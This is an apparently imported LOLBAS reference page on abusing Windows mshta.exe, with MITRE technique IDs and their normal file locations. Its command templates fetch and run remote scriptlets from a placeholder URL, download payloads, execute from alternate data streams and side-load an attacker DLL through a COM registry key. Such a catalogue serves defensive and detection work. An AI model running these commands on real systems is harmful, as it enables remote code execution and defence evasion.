---
title: "Mshta.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, ads, download, execute]
---
# Mshta.exe

Used by Windows to execute html applications. (.hta)

## How attackers use it
- **Execute** (T1218.005): Opens the target .HTA and executes embedded JavaScript, JScript, or VBScript.
  `mshta.exe {PATH:.hta}`
- **Execute** (T1218.005): Executes VBScript supplied as a command line argument.
  `mshta.exe vbscript:Close(Execute("GetObject(""script:{REMOTEURL:.sct}"")"))`
- **Execute** (T1218.005): Executes JavaScript supplied as a command line argument.
  `mshta.exe javascript:a=GetObject("script:{REMOTEURL:.sct}").Exec();close();`
- **ADS** (T1218.005): Opens the target .HTA and executes embedded JavaScript, JScript, or VBScript.
  `mshta.exe "{PATH_ABSOLUTE}:file.hta"`
- **Download** (T1105): It will download a remote payload and place it in INetCache.
  `mshta.exe {REMOTEURL}`
- **Execute** (T1218.005): Reads the default value of `HKCU\Software\Classes\CLSID\{25336920-03F9-11CF-8FD0-00AA00686F13}\InProcServer32` and passes it to LoadLibrary, loading that DLL in-process. Pointing this user-writable value at an attacker DLL side-loads it through the signed mshta.exe with an empty command line.
  `mshta.exe`

## Normal locations
- `C:\Windows\System32\mshta.exe`
- `C:\Windows\SysWOW64\mshta.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
